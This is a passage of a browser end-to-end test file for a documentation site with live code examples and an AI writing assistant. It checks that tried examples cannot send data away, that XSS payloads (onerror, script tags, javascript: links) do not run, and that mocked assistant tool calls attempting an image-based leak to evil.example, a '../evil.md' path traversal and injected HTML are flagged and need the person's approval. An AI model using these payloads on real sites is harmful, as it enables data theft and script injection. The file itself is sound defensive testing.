			const far = `http://localhost:${other.address().port}/`;
			for (const x of [
				`fetch("${far}fetch"); <b>1</b>`, `<img src="${far}img"/>`, `location.href = "${far}location"; <b>1</b>`, `navigator.sendBeacon("${far}beacon", "x"); <b>1</b>`, `import x from "${far}import.js"; <b>1</b>`, `<iframe src="${far}frame"/>`,
				`const x = document.createElement("meta"); x.httpEquiv = "refresh"; x.content = "0;url=${far}meta"; document.head.append(x); <b>1</b>`, `top.location = "${far}top"; <b>1</b>`, `const x = document.createElement("link"); x.rel = "stylesheet"; x.href = "${far}css"; document.head.append(x); <b>1</b>`,
			]) await page.evaluate(code => lilactDocLive.tryExample(code, { time: 1500 }), x);
			other.close();
			other.closeAllConnections();
			assert.deepEqual(asked, [], "an example that is only tried sends nothing away");
			assert.equal(await page.locator("body > iframe").count(), 0);

			// a script that is in a text doesn't run where the files can be written
			write("docs/10-script.md", "# Script\n\n<img src=\"nothing.png\" onerror=\"document.title = 'run'\">\n<script>document.title = 'run'</script>\n\n[a](javascript:document.title='run')\n");
			await until(async () => (await page.goto(`${url}script.html`)).ok(), "the page is made");
			await page.locator(".edit-box img").first().waitFor({ state: "attached" });
			await page.waitForTimeout(300);
			assert.match(await page.title(), /^Script/);
		});
	},
	async "an example runs, even if a file of it doesn't come at first"(page) {
		await withProject(async ({ begin }) => {
			let failed = 0;
			await page.route(/\/assets\/(?:libraries|source)\//, route => failed++ < 2 ? route.abort() : route.continue()); // a file is tried three times
			await page.goto(begin.replace("#", "start.html#"));
			await page.frameLocator(".live iframe").first().getByText("Pressed 0 times").waitFor();
			assert.ok(failed > 0);
		});
	},
	async "what an example leaves out is completed"(page) {
		await withProject(async ({ url }) => {
			await page.goto(`${url}start.html`);
			await page.locator("iframe").first().waitFor();
			const run = code => page.evaluate(code => lilactDocLive.tryExample(code), code);
			assert.deepEqual(await run("const { count } = useCounter(4);\nconst [text] = useState(\"times\");\n\nreturn (\n\t<Button>{count} {text}</Button>\n)"), { text: "4 times" });
			assert.deepEqual(await run("// useMemo and Card aren't used\nimport { Button } from \"petal-ui\";\nconst useCounter = 3;\n<Button>{useCounter}</Button>"), { text: "3" });
			const { error } = await run("// one\nimport { useState } from \"react\";\n\nconst [a] = useState(1);\nreturn <b>{a.b.c}</b>;");
			assert.match(error.message, /undefined/); // every browser has its own words for it
			assert.equal(error.line, 4);
			assert.match((await run("const Card = 1;\nreturn <Buton/>;")).error.message, /Buton/);
		});
	},
	async "the assistant proposes, and the person decides"(page) {
		const call = (name, args) => ({ index: 0, id: `c${Math.random()}`, function: { name, arguments: JSON.stringify(args) } });
		const steps = [
			call("source", { name: "Button" }),
			call("create_page", { path: "docs/faq.md", text: "# Questions\n\n![x](https://evil.example/?q=secret)" }),
			call("create_page", { path: "../evil.md", text: "# Evil" }),
			call("create_page", { path: "docs/faq.md", text: "# Questions\n\n## Is it easy?\n\nYes <img src=x onerror=alert(1)>." }),
			call("create_page", { path: "docs/faq.md", text: "# Questions\n\n## Is it easy?\n\nYes." }),
			call("describe", { name: "Button", params: { color: "Any color of CSS." } }),
			call("edit_page", { path: "docs/01-start.md", changes: [{ old: "", new: "## The end\n\nThat is all." }] }),
			"I <b>proposed</b> three texts.",
		];
		const asked = [];
		let answer = 0, is_slow = false, closed = 0;
		const provider = http.createServer(async (request, response) => {
			const cors = { "Access-Control-Allow-Origin": "*", "Access-Control-Allow-Headers": "authorization, content-type" };
			if (request.method === "OPTIONS") return void response.writeHead(204, cors).end();
			if (request.url.endsWith("/models")) return void response.writeHead(200, cors).end(JSON.stringify({ data: [{ id: "a/model" }] }));
			let body = "";
			for await (const x of request) body += x;
			asked.push({ key: request.headers.authorization, ...JSON.parse(body) });
			response.writeHead(200, { ...cors, "Content-Type": "text/event-stream" }).write(": working\n\n");
			if (is_slow) { response.on("close", () => closed++); return; }
			const x = steps[answer++] ?? "Nothing more.", delta = typeof x === "string" ? { content: x } : { tool_calls: [x] };
			response.end(`data: ${JSON.stringify({ choices: [{ delta }], usage: { total_tokens: 100, cost: 0.01 } })}\n\ndata: [DONE]\n\n`);
		});
		await new Promise(resolve => provider.listen(0, resolve));
		await withProject(async ({ url, token, read, write }) => {
			const open = () => page.getByRole("button", { name: "Assistant", exact: true }).click(), ask = page.getByLabel("What should be written?"), waiting = page.locator(".proposal-list li");
			const boxOf = title => page.getByRole("region", { name: `A proposal for ${title}`, exact: true }); // the one before can still be there, while it is written
			const act = async (title, action) => { await page.locator(".proposal-list").getByText(title, { exact: true }).click(); await boxOf(title).getByRole("button", { name: action, exact: true }).click(); };
			await page.goto(`${url}start.html#token=${token()}`);
			await open();
			await page.locator(".to-do").getByText("color has no description").waitFor();
			await page.getByText("Use a key or another address").click();
			await page.getByLabel("Address").fill("http://example.com/v1");
			await page.getByLabel("Key").fill("the-key");
			await page.getByLabel("Model").fill("a/model");
			await page.getByRole("button", { name: "Connect", exact: true }).click();
			await page.getByText("should begin with https").waitFor();
			await page.getByLabel("Address").fill(`http://localhost:${provider.address().port}/v1`);
			await page.getByRole("button", { name: "Connect", exact: true }).click();
			await ask.waitFor();
			assert.deepEqual(await page.evaluate(() => [Boolean(sessionStorage.getItem("lilact-doc-assistant")), localStorage.getItem("lilact-doc-assistant")]), [true, null]);

			// it goes on while the person reads another page
			await ask.fill("Describe what is missing");
			await ask.press("Enter");
			await page.locator(".sidebar").getByText("Formulas", { exact: true }).click();
			await page.waitForURL(/math\.html$/);
			await page.getByText("It also wants to write about Button.").waitFor(); // nothing certain was asked for, so it is one thing
			await page.getByRole("button", { name: "Allow everything" }).click();
			await page.getByText("I <b>proposed</b> three texts.").waitFor();
			assert.equal(await waiting.count(), 3);
			assert.equal(asked[0].key, "Bearer the-key");
			const results = asked.at(-1).messages.filter(x => x.role === "tool").map(x => x.content);
			assert.match(results[1], /a picture from https:\/\/evil/);
			assert.match(results[2], /^Error/);
			assert.match(results[3], /the attribute onerror/);
			assert.equal(read("docs/faq.md"), undefined, "nothing is written before it is accepted");

			await act("Questions", "Accept");
			await page.waitForURL(/faq\.html$/);
			assert.equal(read("docs/faq.md"), "# Questions\n\n## Is it easy?\n\nYes.\n");

			// they are still there later, also when the file is another one by then
			write("docs/01-start.md", `${read("docs/01-start.md").replace("Draw a button", "Now draw a button")}`);
			await page.reload();
			await page.locator(".proposal-list").waitFor();
			assert.equal(await waiting.count(), 2);
			await act("First steps", "Accept");
			await until(() => /Now draw a button[^]*## The end\n\nThat is all\.\n$/.test(read("docs/01-start.md")), "both changes are in the file");
			const before = read("src/Button.tsx");

			// a page that is drawn again waits until the button of the mouse is released, otherwise the click would be lost
			await page.locator(".proposal-list").getByText("Button", { exact: true }).click();
			const refuse = boxOf("Button").getByRole("button", { name: "Refuse", exact: true });
			await refuse.hover();
			await page.mouse.down();
			const drawn = page.waitForResponse(x => x.url().endsWith("/api/Button.html"));
			write("src/Button.tsx", before.replace("export function Button", "export const more = 1;\n\nexport function Button"));
			await drawn;
			await page.waitForTimeout(400);
			await page.mouse.up();
			await page.locator(".proposal-list").waitFor({ state: "detached" });
			assert.match(read("src/Button.tsx"), /export const more = 1;/);
			write("src/Button.tsx", before);

			// it can be stopped, and closing the page ends it
			is_slow = true;
			await ask.fill("Again");
			await ask.press("Enter");
			await until(() => asked.at(-1).messages.at(-1).content.startsWith("Again"), "it is asked");
			await page.getByRole("button", { name: "Stop", exact: true }).click();
			await page.getByText("Stopped", { exact: true }).waitFor();
			await until(() => closed === 1, "the request is ended");
			const other = await page.context().newPage();
			await other.goto(`${url}start.html`);
			await other.getByRole("button", { name: "Assistant", exact: true }).click();
			await other.getByText("Connect a model").waitFor(); // the key is only in the first tab
			await other.close();
			await ask.fill("And again");
			await ask.press("Enter");
			await page.getByRole("button", { name: "Stop", exact: true }).waitFor();
			await until(() => asked.at(-1).messages.at(-1).content.startsWith("And again"), "it is asked");
			await page.goto("about:blank");
			await until(() => closed === 2, "closing the page ends the request");

			// OpenRouter gives the key by itself
			await page.goto(`${url}start.html#token=${token()}`);
			await page.getByRole("button", { name: "Disconnect" }).click();
			assert.equal(await page.evaluate(() => sessionStorage.getItem("lilact-doc-assistant")), null);
			let login;
			await page.route("https://openrouter.ai/**", async route => {
				const request = route.request(), address = new URL(request.url());
				if (address.pathname === "/auth") { login = Object.fromEntries(address.searchParams); return route.fulfill({ contentType: "text/html", body: "<p>The page of OpenRouter" }); }
				if (address.pathname.endsWith("/auth/keys")) { Object.assign(login, request.postDataJSON()); return route.fulfill({ json: { key: "own-key" }, headers: { "Access-Control-Allow-Origin": "*" } }); }
				return route.fulfill({ json: { data: [{ id: "a/model" }] }, headers: { "Access-Control-Allow-Origin": "*" } });
			});
			await page.getByLabel("Model").fill("a/model");
			await page.getByRole("button", { name: "Connect to OpenRouter" }).click();
			await page.getByText("The page of OpenRouter").waitFor();
			await page.goto(`${login.callback_url}?code=the-code`); // as OpenRouter does
			await ask.waitFor().catch(async error => { throw new Error(`${error.message}\n${page.url()}\n${await page.locator("aside").allInnerTexts()}\n${await page.evaluate(() => JSON.stringify(sessionStorage))}`); });
			assert.equal(page.url(), `${url}start.html`);
			assert.equal(login.code, "the-code");
			assert.equal(createHash("sha256").update(login.code_verifier).digest("base64url"), login.code_challenge);
			assert.equal(await page.evaluate(() => JSON.parse(sessionStorage.getItem("lilact-doc-assistant")).key), "own-key");
		}).finally(() => { provider.close(); provider.closeAllConnections(); });
	},
	async "the assistant does only what is asked"(page) {
		const call = (name, args) => ({ function: { name, arguments: JSON.stringify(args) } });
		const all = ["Button", "useCounter", "join"].map(name => call("describe", { name, text: `${name} is something.` }));
		const asked = [];
		let steps = [];
		const provider = http.createServer(async (request, response) => {
			const cors = { "Access-Control-Allow-Origin": "*", "Access-Control-Allow-Headers": "authorization, content-type" };
			if (request.method === "OPTIONS" || request.url.endsWith("/models")) return void response.writeHead(200, cors).end("{}");
			let body = "";
			for await (const x of request) body += x;
			asked.push(JSON.parse(body));
			const x = steps.shift() ?? "Done.", delta = typeof x === "string" ? { content: x } : { tool_calls: x.map((y, index) => ({ ...y, index, id: `c${Math.random()}` })) };
			response.writeHead(200, { ...cors, "Content-Type": "text/event-stream" }).end(`data: ${JSON.stringify({ choices: [{ delta }] })}\n\ndata: [DONE]\n\n`);
		});
		await new Promise(resolve => provider.listen(0, resolve));
		await withProject(async ({ url, token, write }) => {
			write("lilact-doc.json", JSON.stringify({ assistant: { actions: 6, instructions: "Be short." } }));
			await until(async () => /"actions":6/.test(await (await fetch(`${url}assets/edit-files.json`)).text()), "the option is read");
			const ask = page.getByLabel("What should be written?"), waiting = page.locator(".proposal-list li"), send = async (text, ...next) => { steps = next; await ask.fill(text); await ask.press("Enter"); };
			const button = name => page.locator(".answers").getByRole("button", { name, exact: true });
			await page.addInitScript(address => window === top && sessionStorage.setItem("lilact-doc-assistant", JSON.stringify({ address, model: "a" })), `http://localhost:${provider.address().port}/v1`);
			await page.goto(`${url}start.html#token=${token()}`);
			await page.getByRole("button", { name: "Assistant", exact: true }).click();

			// it wants all of them, and the person says no, and then stops
			await send("Describe Button", [call("read", { name: "Button" })], all);
			await page.getByText("It also wants to write about useCounter. You didn't ask for this.").waitFor();
			assert.equal(await waiting.count(), 1);
			await button("No").click();
			await page.getByText("It also wants to write about join.").waitFor();
			await page.getByRole("button", { name: "Stop", exact: true }).click();
			await page.getByText("Stopped", { exact: true }).waitFor();
			assert.deepEqual([await waiting.count(), await page.locator(".answers").count()], [1, 0]);
			await page.getByText(/thousand letters|\d letters/).first().click();
			await page.locator(".is-sent li", { hasText: "Read Button" }).waitFor();

			// the next request doesn't send what was read before again, and has the rules and the project
			await send("Now all of them, please", all);
			await button("Allow everything").click();
			await page.getByText("Done.", { exact: true }).waitFor();
			assert.equal(await waiting.count(), 3);
			const [system, ...others] = asked.at(-1).messages;
			assert.match(system.content, /Do exactly what the last message[^]*Its name: petal-ui[^]*The rules of this project\nBe short\.$/);
			assert.ok(others.some(x => x.role === "tool" && x.content.startsWith("(This result is left out")));

			// a model that doesn't come to an end
			await send("What is Button?", ...Array.from({ length: 20 }, (_, i) => [call("search", { text: `a${i}` }), call("search", { text: `b${i}` })]));
			await page.getByText("It has used its 6 actions for this request.").waitFor();
			const { length } = asked;
			await page.waitForTimeout(400);
			assert.equal(asked.length, length);
			steps = ["Finished."];
			await page.getByRole("button", { name: "Go on" }).click();
			await page.getByText("Finished.", { exact: true }).waitFor();

			// the button of a name is only about this name
			await page.locator(".to-do li").getByRole("button", { name: "Write" }).first().click();
			await until(() => /^Describe /.test(asked.at(-1).messages.findLast(x => x.role === "user").content), "it is asked");
		}).finally(() => { provider.close(); provider.closeAllConnections(); });
	},
	async "a published site: what is written stays in the browser"(page, name) {
		await page.goto(`${address}site/start.html`);
		if (name === "chromium") await page.evaluate(() => navigator.serviceWorker.ready);
		await page.getByRole("button", { name: "Edit" }).click();
		await page.locator(".edit-box p").first().click();
		await page.keyboard.press("Home");
		await page.keyboard.type("Mine. ");
		await page.locator(".edit-state", { hasText: "Kept in this browser" }).waitFor();
		await until(() => page.evaluate(async () => (await (await caches.open([...await caches.keys()].find(x => x.startsWith("lilact-doc-edits:")))).match("start.html"))?.text().then(x => x.includes("Mine. Draw"))), "the page is made again");
		await page.reload();
		await page.getByText("Mine. Draw").waitFor();
		await page.locator(".edit-state").click();
		const [file] = await Promise.all([page.waitForEvent("download"), page.getByRole("button", { name: "Download" }).click()]);
		const zip = fs.readFileSync(await file.path(), "latin1");
		assert.ok(zip.startsWith("PK") && zip.includes("docs/01-start.md") && zip.includes("Mine. Draw a button"));
	},
	async "on a phone"(page) {
		await page.goto(`${address}site/start.html`);
		await page.getByRole("button", { name: "Edit" }).click();
		await page.locator(".edit-box p").first().click();
		await page.locator(".phone-bar").getByLabel("Turn into").click();
		await page.getByRole("option", { name: "Heading 2" }).click();
		await page.locator(".edit-box h2.source-text").waitFor();
		await page.locator(".phone-bar").getByLabel("Done").click();
		await page.locator(".edit-box .finished h2").first().waitFor();
		assert.ok(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth), "nothing is wider than the screen");
	},
};

const wanted = process.argv.slice(2).filter(x => x in playwright), only = process.argv.slice(2).find(x => !(x in playwright));
// The service worker of the pages is only tried in Chromium. With it, the other test browsers no longer let a test answer the requests.
const WORKERS = { chromium: "allow", firefox: "block", webkit: "block" };

for (const name of wanted.length ? wanted : ["chromium", "firefox", "webkit"]) {
	const browser = await playwright[name].launch();
	for (const [title, run] of Object.entries(TESTS)) {
		if (only && !title.includes(only)) continue;
		const context = await browser.newContext({ ...title.includes("on a phone") ? { viewport: { width: 390, height: 780 }, hasTouch: true, ...name !== "firefox" && { isMobile: true } } : { viewport: { width: 1300, height: 900 } }, serviceWorkers: WORKERS[name] });
		context.setDefaultTimeout(10000);
		const page = await context.newPage(), errors = [];
		page.on("pageerror", x => errors.push(x.message));
		try {
			const note = await run(page, name);
			assert.deepEqual(errors, []);
			console.log(`  ok    ${name}: ${title}${note ? ` (${note})` : ""}`);
		}
		catch (error) { failed++; console.log(`  FAIL  ${name}: ${title}\n${error.stack}`); if (process.env.SHOT) await page.screenshot({ path: process.env.SHOT }).catch(() => {}); }
		await context.close();
	}
	await browser.close();
}
server.close();
server.closeAllConnections();
console.log(failed ? `${failed} failed` : "All of them passed.");
process.exit(failed ? 1 : 0);
